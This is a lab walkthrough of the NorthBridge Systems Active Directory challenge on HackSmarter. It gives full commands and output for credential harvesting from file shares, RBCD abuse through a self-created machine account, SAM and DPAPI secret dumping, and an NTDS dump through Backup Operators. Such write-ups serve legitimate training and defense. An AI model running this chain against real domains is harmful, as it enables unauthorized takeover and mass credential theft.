---
title: "HackSmarter: NorthBridge Systems"
description: Full writeup for NorthBridge Systems on HackSmarter
date: 2026-12-10
tags:
  - hacksmarter
  - AD
image: /assets/img/posts/northBridge/cover.png
difficulty: Hard
categories:
  - Writeups
  - HackSmarter
  - AD Exploitation
author: tr3m0x
permalink: /blog/writeups/hsm/northBridge/
published: true
---


## Scenario

NorthBridge Systems is a multi-host Active Directory lab on HackSmarter running Windows Server 2022. The environment simulates a managed service provider with a Domain Controller and a Jump Box, tiered accounts managed by PAM, and various internal scripts and documentation scattered across file shares. The objective is to chain credential discoveries, Resource-Based Constrained Delegation (RBCD), DPAPI secret extraction, and Backup Operators privileges to fully compromise the domain.

## Objective and Scope

NorthBridge Systems is a managed service provider that has engaged the Hack Smarter Red Team to perform a security assessment against a portion of their environment. The assessment is to be conducted from an assumed breach perspective, as you have been provided credentials for a dedicated service account created specifically for this engagement.

Your point of contact at NorthBridge Systems has authorized testing on the following hosts. Any host outside this scope is considered out of scope and should not be accessed.

- **NORTHDC01** — Domain Controller
- **NORTHJMP01** — Jump Box used by the IT team

The primary objective is to compromise the Domain Controller (NORTHDC01) in order to demonstrate the effectiveness (or lack thereof) of the recent security hardening activities.

![scope](/assets/img/posts/northBridge/scope.png)

#### Starting Credentials

```text
_securitytestingsvc:4kCc$A@NZvNAdK@
```


## Reconnaissance

### NORTHDC01 — Domain Controller (10.1.138.9)

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ sudo rustscan -b 500 -a 10.1.138.9 -- -Pn -oN dc.scan

PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
88/tcp    open  kerberos-sec     syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
389/tcp   open  ldap             syn-ack ttl 126
445/tcp   open  microsoft-ds     syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
636/tcp   open  ldapssl          syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
3389/tcp  open  ms-wbt-server    syn-ack ttl 126
5985/tcp  open  wsman            syn-ack ttl 126
9389/tcp  open  adws             syn-ack ttl 126
```

Standard Domain Controller running Windows Server 2022, with WinRM (5985), RDP (3389), and Global Catalog (3268/3269) all available.

### NORTHJMP01 — Jump Box (10.1.214.131)

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ sudo rustscan -b 500 -a 10.1.214.131 -- -Pn -oN jmp.scan

PORT     STATE SERVICE       REASON
135/tcp  open  msrpc         syn-ack ttl 126
445/tcp  open  microsoft-ds  syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126
5357/tcp open  wsdapi        syn-ack ttl 126
5985/tcp open  wsman         syn-ack ttl 126
```

Minimal attack surface — SMB, RDP, WinRM, and WSD API.


## Active Directory Enumeration

### SMB Shares — DC

No useful shares on the DC with our starting credentials.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc smb 10.1.138.9 -u '_securitytestingsvc' -p '4kCc$A@NZvNAdK@' --shares
SMB         10.1.138.9      445    NORTHDC01        [*] Windows Server 2022 Build 20348 x64 (name:NORTHDC01) (domain:northbridge.corp) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.138.9      445    NORTHDC01        [+] northbridge.corp\_securitytestingsvc:4kCc$A@NZvNAdK@
SMB         10.1.138.9      445    NORTHDC01        [*] Enumerated shares
SMB         10.1.138.9      445    NORTHDC01        Share           Permissions            Remark
SMB         10.1.138.9      445    NORTHDC01        -----           -----------            ------
SMB         10.1.138.9      445    NORTHDC01        ADMIN$                                 Remote Admin
SMB         10.1.138.9      445    NORTHDC01        C$                                     Default share
SMB         10.1.138.9      445    NORTHDC01        IPC$            READ                   Remote IPC
SMB         10.1.138.9      445    NORTHDC01        NETLOGON        READ                   Logon server share
SMB         10.1.138.9      445    NORTHDC01        SYSVOL          READ                   Logon server share
```

### User Enumeration

I enumerated 25 domain users. Several accounts had the description "DO NOT CHANGE PASSWORD -- MANAGED BY PAM", indicating a tiered account structure (T0/T1/T2 suffixed accounts). The `_securitytestingsvc` account was noted as owned by Samantha McCormick.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc smb 10.1.138.9 -u '_securitytestingsvc' -p '4kCc$A@NZvNAdK@' --users-export users.txt
SMB         10.1.138.9      445    NORTHDC01        [*] Windows Server 2022 Build 20348 x64 (name:NORTHDC01) (domain:northbridge.corp) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.138.9      445    NORTHDC01        [+] northbridge.corp\_securitytestingsvc:4kCc$A@NZvNAdK@
SMB         10.1.138.9      445    NORTHDC01        -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.1.138.9      445    NORTHDC01        Administrator                 2025-11-12 21:50:09 2       Built-in account for administering the computer/domain
SMB         10.1.138.9      445    NORTHDC01        Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.1.138.9      445    NORTHDC01        krbtgt                        2025-09-21 01:35:16 0       Key Distribution Center Service Account
SMB         10.1.138.9      445    NORTHDC01        cfullerT2                     2025-09-21 01:45:44 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        csmithT2                      2025-09-21 01:46:39 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        erhodesT0                     2025-09-21 01:47:09 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        gcookT1                       2025-09-21 01:47:39 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        mleeT1                        2025-09-21 01:48:09 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        rhallT1                       2025-09-21 01:48:37 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        smccormickT1                  2025-09-21 01:49:09 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        vmitchellT2                   2025-09-21 01:49:37 0       DO NOT CHANGE PASSWORD -- MANAGED BY PAM
SMB         10.1.138.9      445    NORTHDC01        jgoodman                      2025-09-21 01:51:09 0
SMB         10.1.138.9      445    NORTHDC01        mlee                          2025-09-21 01:51:54 0
SMB         10.1.138.9      445    NORTHDC01        smccormick                    2025-09-21 01:52:40 0
SMB         10.1.138.9      445    NORTHDC01        bsandersen                    2025-09-21 01:53:32 0
SMB         10.1.138.9      445    NORTHDC01        cfuller                       2025-09-21 01:54:04 0
SMB         10.1.138.9      445    NORTHDC01        csmith                        2025-09-21 01:54:33 0
SMB         10.1.138.9      445    NORTHDC01        vmitchell                     2025-09-21 01:55:11 0
SMB         10.1.138.9      445    NORTHDC01        awilliams                     2025-09-21 01:57:14 0
SMB         10.1.138.9      445    NORTHDC01        erhodes                       2025-09-21 01:57:44 0
SMB         10.1.138.9      445    NORTHDC01        gcook                         2025-09-21 01:58:11 0
SMB         10.1.138.9      445    NORTHDC01        rhall                         2025-09-21 01:58:37 0
SMB         10.1.138.9      445    NORTHDC01        _backupsvc                    2025-09-21 02:00:44 0
SMB         10.1.138.9      445    NORTHDC01        _securitytestingsvc           2025-09-21 02:01:19 0       2025 - Used to support third-party security assessments. Owner, Samantha McCormick
SMB         10.1.138.9      445    NORTHDC01        _svrautomationsvc             2025-09-21 02:01:45 0
SMB         10.1.138.9      445    NORTHDC01        [*] Enumerated 25 local users: NORTHBRIDGE
```

### Dead Ends

No Kerberoastable or AS-REP roastable accounts.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc ldap 10.1.138.9 -u '_securitytestingsvc' -p '4kCc$A@NZvNAdK@' --kerberoasting hashes.txt
LDAP        10.1.138.9      389    NORTHDC01        [*] Total of records returned 0
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ impacket-GetNPUsers northbridge.corp/ -usersfile users.txt -request
# All users: "doesn't have UF_DONT_REQUIRE_PREAUTH set"
```

### BloodHound Collection

BloodHound confirmed our starting account was essentially useless — `_securitytestingsvc` was only a member of `Domain Users` with no outbound object control.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ rusthound-ce -i 10.1.138.9 -u '_securitytestingsvc' -p '4kCc$A@NZvNAdK@' -c All -z --domain northbridge.corp -f NORTHDC01.northbridge.corp
```

![bh](/assets/img/posts/northBridge/bh.png)

RustHound-CE did note **11 enabled certificate templates** and an Enterprise CA — worth revisiting later, but the immediate path forward was elsewhere.


## Credential Discovery — Jump Box Shares

### Network Shares on NORTHJMP01

Turning to the jump box, I found a `Network Shares` share with READ access.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc smb 10.1.214.131 -u '_securitytestingsvc' -p '4kCc$A@NZvNAdK@' --shares
SMB         10.1.214.131    445    NORTHJMP01       [*] Windows Server 2022 Build 20348 x64 (name:NORTHJMP01) (domain:northbridge.corp) (signing:True) (SMBv1:False)
SMB         10.1.214.131    445    NORTHJMP01       [+] northbridge.corp\_securitytestingsvc:4kCc$A@NZvNAdK@
SMB         10.1.214.131    445    NORTHJMP01       [*] Enumerated shares
SMB         10.1.214.131    445    NORTHJMP01       Share           Permissions            Remark
SMB         10.1.214.131    445    NORTHJMP01       -----           -----------            ------
SMB         10.1.214.131    445    NORTHJMP01       ADMIN$                                 Remote Admin
SMB         10.1.214.131    445    NORTHJMP01       C$                                     Default share
SMB         10.1.214.131    445    NORTHJMP01       IPC$            READ                   Remote IPC
SMB         10.1.214.131    445    NORTHJMP01       Network Shares  READ
```

I downloaded everything from the share. It contained four folders: `Archive`, `Security`, `Service Desk`, and `Wintel Engineering`.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ impacket-smbclient '_securitytestingsvc:4kCc$A@NZvNAdK@'@10.1.214.131
# use Network Shares
# ls
drw-rw-rw-          0  Mon Sep 22 22:57:06 2025 .
drw-rw-rw-          0  Sun Sep 21 02:33:15 2025 ..
drw-rw-rw-          0  Mon Sep 22 22:57:06 2025 Archive
drw-rw-rw-          0  Mon Sep 22 22:57:06 2025 Security
drw-rw-rw-          0  Mon Sep 22 22:57:06 2025 Service Desk
drw-rw-rw-          0  Mon Sep 22 22:57:06 2025 Wintel Engineering
# rget *
[*] Downloading Archive/backup.bat
[*] Downloading Security/Get-DomainObjectDACL.ps1
[*] Downloading Security/PingCastle_3.4.1.38.zip
[*] Downloading Service Desk/Onboarding Checklist.txt
[*] Downloading Service Desk/Password reset instructions.txt
[*] Downloading Wintel Engineering/Microsoft.ActiveDirectory.Management.dll
[*] Downloading Wintel Engineering/Privileged accounts notes.txt
[*] Downloading Wintel Engineering/ADCS Review/EmilyTest2025.txt
[*] Downloading Wintel Engineering/ADCS Review/NorthbridgeMachineAuth.txt
[*] Downloading Wintel Engineering/ADCS Review/NorthDomainControllerAuth.txt
[*] Downloading Security/sm/sam scratchpad.txt
```

### Hardcoded Passwords

After analyzing the downloaded files, two hardcoded passwords stood out.

The first was inside `Archive/backup.bat` — a script used to push nightly build logs to a backup server:

```bat
@echo off
REM === Upload.bat ===
REM Used to push nightly build logs to backup server

SET PSCP="\\NORTHFILESRV01\Department Shares\IT\Tools\putty\pscp.exe"
SET USER=_backupautomation
SET PASS=[REDACTED]
SET DEST=10.10.99.12
SET REMOTE_PATH=/srv/build_logs/

%PSCP% -pw %PASS% "C:\BuildLogs\build_output.log" %USER%@%DEST%:%REMOTE_PATH%
%PSCP% -pw %PASS% "C:\BuildLogs\build_summary.txt" %USER%@%DEST%:%REMOTE_PATH%
```

The second was inside `Service Desk/Password reset instructions.txt` — the Service Desk's internal procedure had the temporary password hardcoded in the reset command:

```text
Northbridge Systems – Password Reset Script

1. Open PowerShell as a domain user with reset privileges.

2. Run the following command to reset the user's password:

   Set-ADAccountPassword -Identity "username" -NewPassword (ConvertTo-SecureString "[REDACTED]" -AsPlainText -Force)

3. OPTIONAL: If the user should change their password at next login:

   Set-ADUser -Identity "username" -ChangePasswordAtLogon $true
```

I sprayed both discovered passwords against all users on both hosts, including local auth — none worked.


## RDP to NORTHJMP01

Going back to test other access methods for the starting credentials, I found that RDP worked on the jump box.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc rdp 10.1.214.131 -u '_securitytestingsvc' -p '4kCc$A@NZvNAdK@'
RDP         10.1.214.131    3389   NORTHJMP01       [*] Windows Server 2022 Build 20348 (name:NORTHJMP01) (domain:northbridge.corp) (nla:True)
RDP         10.1.214.131    3389   NORTHJMP01       [+] northbridge.corp\_securitytestingsvc:4kCc$A@NZvNAdK@ (Pwn3d!)
```

### Scripts Folder

Once inside via RDP, I found a `C:\Scripts` folder containing two interesting subdirectories.

```powershell
PS C:\Scripts> dir '.\AD Domain Backup\'

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         9/21/2025   2:33 AM            756 Invoke-NorthADBackup.ps1
-a----         9/21/2025   2:44 AM            718 Password.txt
-a----         9/21/2025   2:33 AM           1336 Readme.txt


PS C:\Scripts> dir '.\Server Build Automation\'

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         9/21/2025   2:34 AM           1295 Readme.txt
-a----         9/22/2025  10:03 PM           2687 ServerBuildAutomation.ps1
```

The `AD Domain Backup` folder contained an encrypted blob of the `_backupsvc` password — not immediately useful, but a hint that this account would come into play later.

![rdp_found_pwd](/assets/img/posts/northBridge/rdp_found_pwd.png)

The `Server Build Automation/Readme.txt` contained the `_svrautomationsvc` credentials in an example usage line:

```text
Example usage:
"C:\Scripts\Server Build Automation\ServerBuildAutomation.ps1" -DomainName northbridge.local -DomainJoinUser _svrautomationsvc -DomainJoinPassword [REDACTED]
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc rdp 10.1.214.131 -u _svrautomationsvc -p '[REDACTED]'
RDP         10.1.214.131    3389   NORTHJMP01       [*] Windows Server 2022 Build 20348 (name:NORTHJMP01) (domain:northbridge.corp) (nla:True)
RDP         10.1.214.131    3389   NORTHJMP01       [+] northbridge.corp\_svrautomationsvc:[REDACTED] (Pwn3d!)
```


## Privilege Escalation — RBCD on NORTHJMP01

### Enumerating Writable Objects

Using RustyAD (mu own implementation of bloodyAD in rust), I checked what objects `_svrautomationsvc` had write access to.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ rustyad --host 10.1.138.9 -u _svrautomationsvc -p '[REDACTED]' get writable
2026-12-10T12:05:08.420114Z  INFO Connected to 10.1.138.9 (domain: northbridge.corp)
┌─[ Server Automation ]──────────────────────────────────────────────────────┐
│ CN=Server Automation,OU=ServiceAccounts,OU=Accounts,DC=northbridge,DC=corp │
│ permission: WRITE                                                          │
└────────────────────────────────────────────────────────────────────────────┘

┌─[ ServerProvisioning ]──────────────────────────────────┐
│ OU=ServerProvisioning,OU=Servers,DC=northbridge,DC=corp │
│ permission: CREATE_CHILD; DELETE_CHILD                  │
└─────────────────────────────────────────────────────────┘

┌─[ NORTHJMP01 ]────────────────────────────────────────────────┐
│ CN=NORTHJMP01,OU=Production,OU=Servers,DC=northbridge,DC=corp │
│ permission: WRITE                                             │
└───────────────────────────────────────────────────────────────┘
```

Two critical permissions: **WRITE on NORTHJMP01** (can configure RBCD delegation) and **CREATE_CHILD on ServerProvisioning OU** (can create computer objects).

### MAQ = 0 Workaround

The domain's `MachineAccountQuota` was set to 0, meaning regular users can't create machine accounts domain-wide. However, since we had `CREATE_CHILD` on the `ServerProvisioning` OU, we could add a computer account directly inside it — bypassing the MAQ restriction entirely.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ bloodyAD --host 10.1.138.9 -u _svrautomationsvc -p '[REDACTED]' get object 'DC=NORTHBRIDGE,DC=CORP' --attr ms-DS-MachineAccountQuota

distinguishedName: DC=NORTHBRIDGE,DC=CORP
ms-DS-MachineAccountQuota: 0
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ bloodyAD --host 10.1.138.9 -u _svrautomationsvc -p '[REDACTED]' add computer --ou 'OU=SERVERPROVISIONING,OU=SERVERS,DC=NORTHBRIDGE,DC=CORP' 'fake' 'Password123@'
[+] fake$ created
```

### Setting Up RBCD

I configured Resource-Based Constrained Delegation on NORTHJMP01 to allow our `fake$` machine account to impersonate users on it.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ bloodyAD --host 10.1.138.9 -u _svrautomationsvc -p '[REDACTED]' add rbcd 'CN=NORTHJMP01,OU=PRODUCTION,OU=SERVERS,DC=NORTHBRIDGE,DC=CORP' 'CN=fake,OU=SERVERPROVISIONING,OU=SERVERS,DC=NORTHBRIDGE,DC=CORP'
[!] No security descriptor has been returned, a new one will be created
[+] CN=fake,OU=SERVERPROVISIONING,OU=SERVERS,DC=NORTHBRIDGE,DC=CORP can now impersonate users on CN=NORTHJMP01,OU=PRODUCTION,OU=SERVERS,DC=NORTHBRIDGE,DC=CORP via S4U2Proxy
```

### Impersonating a Local Admin

BloodHound showed that the `NORTHJMP01PRIV` group — containing `gcookT1`, `mleeT1`, `rhallT1`, and `smccormickT1` — had local admin rights on NORTHJMP01.

![bh_jmp_priv](/assets/img/posts/northBridge/bh_jmp_priivleged_users.png)

Requested a service ticket impersonating `smccormickT1` on NORTHJMP01.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ getST.py -spn 'cifs/NORTHJMP01.NORTHBRIDGE.CORP' -impersonate 'SMCCORMICKT1' 'NORTHBRIDGE.CORP/fake$:Password123@'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Getting TGT for user
[*] Impersonating SMCCORMICKT1
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in SMCCORMICKT1@cifs_NORTHJMP01.NORTHBRIDGE.CORP@NORTHBRIDGE.CORP.ccache
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ export KRB5CCNAME=SMCCORMICKT1@cifs_NORTHJMP01.NORTHBRIDGE.CORP@NORTHBRIDGE.CORP.ccache

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc smb 10.1.214.131 -k --use-kcache
SMB         10.1.214.131    445    NORTHJMP01       [*] Windows Server 2022 Build 20348 x64 (name:NORTHJMP01) (domain:northbridge.corp) (signing:True) (SMBv1:False)
SMB         10.1.214.131    445    NORTHJMP01       [+] NORTHBRIDGE.CORP\SMCCORMICKT1 from ccache (Pwn3d!)
```


## Local Admin on NORTHJMP01

### SAM Dump and Shell

I dumped the local SAM database to get the local Administrator hash, then used it to get a WinRM shell.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc smb 10.1.214.131 -k --use-kcache --sam
SMB         10.1.214.131    445    NORTHJMP01       [*] Dumping SAM hashes
SMB         10.1.214.131    445    NORTHJMP01       Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
SMB         10.1.214.131    445    NORTHJMP01       Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         10.1.214.131    445    NORTHJMP01       DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ evil-winrm-py -i 10.1.214.131 -u Administrator -H [REDACTED]
evil-winrm-py PS C:\Users\Administrator> type Desktop/user.txt
[REDACTED]
```


## DPAPI — Extracting _backupsvc Credentials

I remembered the encrypted `_backupsvc` password blob from the AD Domain Backup scripts. As local admin, I could now extract DPAPI secrets to decrypt scheduled task credentials.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc smb 10.1.214.131 -k --use-kcache --dpapi
SMB         10.1.214.131    445    NORTHJMP01       [*] Dumping LSA secrets to get DPAPI SYSTEM keys
SMB         10.1.214.131    445    NORTHJMP01       [+] Got 68 decrypted masterkeys.
SMB         10.1.214.131    445    NORTHJMP01       [+] Looting secrets...
SMB         10.1.214.131    445    NORTHJMP01       [SYSTEM][CREDENTIAL] Domain:batch=TaskScheduler:Task:{749E95F2-638A-4C24-B478-22FB7A4BED13} - NORTHBRIDGE\_backupsvc:[REDACTED]
```

The `_backupsvc` password was stored in a Windows Task Scheduler credential. DPAPI decryption with the SYSTEM masterkeys recovered it in plaintext.


## Domain Admin — Backup Operators

### _backupsvc is in Backup Operators

BloodHound confirmed that `_backupsvc` was a member of the **Backup Operators** group — a privileged built-in group that can read any file on the DC, including the SAM, SECURITY, and NTDS databases.

![bh2](/assets/img/posts/northBridge/bh2.png)

### NTDS Dump

NetExec's `backup_operator` module automates the entire chain: it saves the SAM and SECURITY hives via the remote registry backup privilege, extracts the boot key, then uses the DC's machine account to dump the full NTDS database.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/NorthBridge]
└─$ nxc smb 10.1.138.9 -u '_backupsvc' -p '[REDACTED]' -M backup_operator
SMB         10.1.138.9      445    NORTHDC01        [+] northbridge.corp\_backupsvc:[REDACTED]
BACKUP_O... 10.1.138.9      445    NORTHDC01        [*] Triggering RemoteRegistry to start through named pipe...
BACKUP_O... 10.1.138.9      445    NORTHDC01        Saved HKLM\SAM to \\10.1.138.9\SYSVOL\SAM_MRPcyOzV
BACKUP_O... 10.1.138.9      445    NORTHDC01        Saved HKLM\SECURITY to \\10.1.138.9\SYSVOL\SECURITY_MRPcyOzV
BACKUP_O... 10.1.138.9      445    NORTHDC01        [*] Attempting to retrieve boot key live from the remote registry...
BACKUP_O... 10.1.138.9      445    NORTHDC01        Boot key retrieved live -- skipping SYSTEM hive save/download.
BACKUP_O... 10.1.138.9      445    NORTHDC01        Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
...
SMB         10.1.138.9      445    NORTHDC01        [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.1.138.9      445    NORTHDC01        Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
SMB         10.1.138.9      445    NORTHDC01        [+] Dumped 28 NTDS hashes to /home/tr3m0x/.nxc/logs/ntds/NORTHDC01_10.1.138.9_2026-12-10_144102.ntds
SMB         10.1.138.9      445    NORTHDC01        [+] northbridge.corp\Administrator:[REDACTED] (Pwn3d!)
```

Full NTDS dump — every domain account hash including the Domain Administrator.

### Domain Admin Shell

```zsh
evil-winrm-py PS C:\Users\Administrator> type Desktop/root.txt
[REDACTED]
```


And that's it for NorthBridge Systems!
